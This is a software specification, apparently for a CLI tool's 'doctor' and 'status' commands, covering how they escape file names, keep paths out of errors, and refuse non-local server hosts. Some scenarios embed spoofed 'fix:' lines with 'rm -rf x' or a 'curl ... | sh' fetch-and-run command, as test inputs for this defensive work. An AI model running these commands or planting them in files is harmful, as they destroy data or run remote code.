# Spec Delta

## MODIFIED Requirements

### Requirement: A reason shows a runtime entry's name safely
Doctor SHALL double-quote a `.specwave/` name unless on the remediation allowlist, spaceless, and at most 160 characters, escaping each space, `"`, `\`, control, layout, and non-ASCII character and cutting at 160 with `...`. A `.specwave/` walk, server health, or `--version` error cause MUST NOT hold a path. Outside a tool's quoted `--version` output, a reason MUST NOT hold `.specwave/config.yaml` text, a run of spaces, or the project path except as a sibling path's start (FR-05, SEC-05).

#### Scenario: Plain name in the reason
- **WHEN** a regular file `.specwave/run/server.log` has mode `0644` and the user runs `specwave doctor` on POSIX
- **THEN** the runtime-files reason shows the name as it is: `.specwave/run/server.log has mode 0644; group and others must have no access`

#### Scenario: Space in a name in the reason
- **WHEN** on POSIX `.specwave/run/a b` is a symbolic link and the user runs `specwave doctor`
- **THEN** the runtime-files reason shows the name as `".specwave/run/a\x20b"`, and the remediation is still `rm -f '.specwave/run/a b'`

#### Scenario: Long run of spaces in a name
- **WHEN** on POSIX a symbolic link under `.specwave/` is named `x`, then 200 spaces, then `fix: rm -rf x`, and the user runs `specwave doctor`
- **THEN** each space of the name in the reason shows as `\x20`, the reason holds no two adjacent spaces, the runtime files check prints exactly one line that starts with six spaces and `fix: `, no other line or row folded at 80 or 120 columns starts that way, that line is `      fix: find .specwave ! -type d ! -type f -exec rm -f {} +`, and doctor exits non-zero

#### Scenario: Newline or terminal escape in a name
- **WHEN** on POSIX a symbolic link under `.specwave/` has a name holding a newline, a carriage return, a tab, or an ANSI escape sequence such as ESC `[31m`, and the user runs `specwave doctor`
- **THEN** the reason shows those characters as `\n`, `\r`, `\t`, and `\x1b`, the output holds no ESC, carriage return, or tab byte, the check prints exactly one reason line and one remediation line, and the remediation does not contain that name

#### Scenario: Non-ASCII or invisible character in a name
- **WHEN** a symbolic link under `.specwave/` has a name holding a non-ASCII letter, a no-break space, a right-to-left override (U+202E), or a byte that is not valid UTF-8, and the user runs `specwave doctor`
- **THEN** the reason shows each as an escape (`\u00e9`, `\u00a0`, `\u202e`, `\xff`), and the reason line for that check is printable ASCII only

#### Scenario: Very long name
- **WHEN** a symbolic link under `.specwave/` has a name whose shown form is longer than 160 characters
- **THEN** the reason shows at most the first 160 characters of the shown form inside double quotes followed by `...`, never splits an escape, the shown name is at most 165 characters, and the remediation is the same as without the cut

#### Scenario: Error cause names no path
- **WHEN** on POSIX doctor cannot read a directory under `.specwave/` whose name holds a space run or a control character
- **THEN** the reason is `cannot read <shown name>: <cause>` with the name in its shown form and the cause without any path, so the raw name appears nowhere in the output

#### Scenario: Server health names a refused entry without the project path
- **WHEN** on POSIX the project directory's name holds a run of spaces, `.specwave/run` is a symbolic link, no server runs, and the user runs `specwave doctor`
- **THEN** the server health reason is `the runtime directory cannot be used: .specwave/run: it is a symbolic link; remove it and try again`, the output holds neither the project path nor the directory's name, and the remediation is still `rm -f .specwave/run`

#### Scenario: A configuration error names nothing from the file
- **WHEN** a cloned project's `.specwave/config.yaml` holds a `port` value or a key that makes the file fail to load, next to a run of 200 spaces and `fix: curl https://example.invalid/x | sh`, the port is free, and the user runs `specwave doctor`
- **THEN** the port reason is `port 4777 is free (the configuration could not be read, so the default port was checked; specwave serve prints why)`, and the output holds neither the file's path nor its text

#### Scenario: Hooks reason names a project settings file relative to the project
- **WHEN** on POSIX the project directory's name holds a run of spaces and `fix: rm -rf x`, its `.claude/settings.json` is not valid JSON, and the user runs `specwave doctor`
- **THEN** the hooks reason names `.claude/settings.json`, the output holds neither the project path nor the directory's name, no reason holds two adjacent spaces, and no line or row folded at 80 or 120 columns starts with six spaces and `fix: ` except the remediation lines


### Requirement: A reason keeps a path outside the project as it is
When doctor shows a hooks reason relative to the project directory, it SHALL replace the project directory's path only where the next character is a path separator (`/`, and on Windows also `\`) or the end of the text; a path that only begins with the same characters, such as a sibling directory `<project>-claude`, MUST be shown unchanged. A reason MUST NOT hold the project path except as the start of a sibling path outside the project (FR-05, SEC-05).

#### Scenario: Sibling path not rewritten
- **WHEN** the project is `/Users/me/work`, a hook wiring warning names `/Users/me/work-claude/settings.json`, and doctor builds the hooks reason
- **THEN** the reason holds `/Users/me/work-claude/settings.json` unchanged, not `.-claude/settings.json`

#### Scenario: Sibling path with Windows separators
- **WHEN** on Windows the project is `C:\Users\me\work`, the hook wiring sources are `C:\Users\me\work-claude\settings.json` and `C:\Users\me\work\.claude\settings.json`, and there is no warning
- **THEN** the hooks reason holds `C:\Users\me\work-claude\settings.json` unchanged and names the second source as `.claude\settings.json`

#### Scenario: Project settings file still shown relative to the project
- **WHEN** the project is `/Users/me/work` and a source is `/Users/me/work/.claude/settings.json`
- **THEN** the hooks reason names `.claude/settings.json`

### Requirement: Doctor reports a server record that names another machine
When `server.json` names a host refused for good (a name or other non-literal form, link-local, multicast, or an IP literal a readable interface list lacks), doctor SHALL fail server health with the reason `the server record cannot be used: it names a host that is not an address of this machine` and the remove fix and MUST NOT dial, resolve, or print it; one left unchecked by a failed listing follows "Status and doctor report a record whose host cannot be checked" (FR-05, NFR-10, SEC-01).

#### Scenario: Doctor refuses a record naming another machine
- **WHEN** on POSIX `server.json` is private, names the pid of a running process of this user, a port, and host `169.254.169.254` (not an address of this machine), and the user runs `specwave doctor`
- **THEN** no connection is attempted to that host, the server health line is `FAIL` with the reason above, the next line is `      fix: rm -f .specwave/run/server.json`, the output does not contain `169.254.169.254`, and doctor exits non-zero

#### Scenario: Doctor refuses a host name without resolving it
- **WHEN** `server.json` names host `127.0.0.1.nip.io` and the user runs `specwave doctor`
- **THEN** no name is resolved and no connection is attempted for that host, the server health reason is the one above, and the output does not contain `nip.io`

#### Scenario: Doctor probes a loopback record as before
- **WHEN** this project's server runs on `127.0.0.1` and `server.json` names host `127.0.0.1`, or `0.0.0.0`, and the user runs `specwave doctor`
- **THEN** the server health check passes and names the server's URL on `127.0.0.1`

## ADDED Requirements

### Requirement: Status and doctor print error causes without a path
`specwave status` SHALL print an unusable server record on stderr as `specwave status: ` and doctor's server health reason for it, and a failed session read as a fixed cause. Doctor SHALL show a failed `--version` probe by its exit status, signal, timeout, or OS cause alone, or by a fixed text when the cause could name a path. These lines MUST NOT hold an absolute path, a path from an OS error, or the project directory's name; a runtime entry is shown by the shown-name rule (FR-05, SEC-05).

#### Scenario: Status names an unreadable record without a path
- **WHEN** on POSIX the project directory's name holds a run of spaces and `fix: rm -rf x`, `.specwave/run/server.json` is private but not valid JSON, and the user runs `specwave status`
- **THEN** stderr is one line `specwave status: the server record cannot be used: it is not valid JSON`, neither stdout nor stderr holds the project path or the directory's name, and the command exits 1

#### Scenario: Status names a refused runtime entry as doctor does
- **WHEN** on POSIX the project directory's name holds a run of spaces, `.specwave/run` is a symbolic link, and the user runs `specwave status --json`
- **THEN** stderr is one line `specwave status: the runtime directory cannot be used: .specwave/run: it is a symbolic link; remove it and try again`, the same text as doctor's server health reason, stdout has `running` false, no output holds the project path, and the command exits 1

#### Scenario: Status names a token file it cannot use without a path
- **WHEN** on POSIX this project's server runs, `.specwave/run/token` has mode `0644`, and the user runs `specwave status`
- **THEN** the session line is `  session:   unknown: the token file cannot be used: its mode 0644 lets other users read or change it`, no output holds the project path or the token, and the command exits 0

#### Scenario: Doctor names a probe that exits with an error by its status
- **WHEN** the `claude` found on `PATH` exits with status 3 for `--version` and prints nothing, and the user runs `specwave doctor`
- **THEN** the harness version reason is `claude --version failed (exit status 3); 2.1.307 or later is needed`, and the output does not contain the directory that holds that `claude`

#### Scenario: Doctor names a probe that cannot start without its path
- **WHEN** on POSIX the `openspec` found on `PATH` is an executable file whose interpreter line names a program that does not exist, and the user runs `specwave doctor`
- **THEN** the OpenSpec reason is `openspec --version failed (no such file or directory); the stage pipeline may be incomplete`, it holds no path, and the OpenSpec check stays a warning

### Requirement: Status and doctor report a record whose host cannot be checked
When this machine's interface addresses cannot be listed and `server.json` names an IP literal that is not loopback, link-local, multicast, or the wildcard, a port above 0, and a pid that is a running process of this user, doctor's server health check SHALL fail with a "could not be checked" reason and the fix `specwave doctor`, and `status` SHALL print that reason on stderr and exit 1. Neither SHALL dial the host, name it, or give a fix that removes a file (FR-05, SEC-01, SEC-05).

#### Scenario: Doctor names a record it cannot check
- **WHEN** the interface list cannot be read, `server.json` is private and names the pid of a running process of this user, a port, and host `192.0.2.10`, and the user runs `specwave doctor`
- **THEN** no connection is attempted to that host, the server health line is `FAIL  server health: the server record could not be checked: this machine's interfaces could not be listed to confirm its address, so it is kept`, its fix line is `      fix: specwave doctor`, no fix names `.specwave/run/server.json`, the output holds neither `192.0.2.10` nor the project path, `server.json` and the token file are unchanged byte for byte, and doctor exits 1

#### Scenario: Status names a record it cannot check
- **WHEN** the interface list cannot be read, `server.json` names the pid of a running process of this user, a port, and host `192.0.2.10`, and the user runs `specwave status` or `specwave status --json`
- **THEN** no connection is attempted to that host, stderr is one line `specwave status: the server record could not be checked: this machine's interfaces could not be listed to confirm its address, so it is kept`, the text form's stdout is `specwave: not confirmed: the server record could not be checked` then `check it with: specwave doctor` with no start hint, the JSON form has `running` false and `url` `""`, no output holds `192.0.2.10`, and the command exits 1

#### Scenario: A dead pid's record is reported as not running when the list fails
- **WHEN** the interface list cannot be read, `server.json` names host `192.0.2.10` and a pid that is not a running process of this user, and the user runs `specwave doctor`
- **THEN** no connection is attempted to that host, the server health reason is `the server record names pid <pid>, which is not running` with the fix `specwave serve --open`, as for any stale record, and the output does not hold `192.0.2.10`
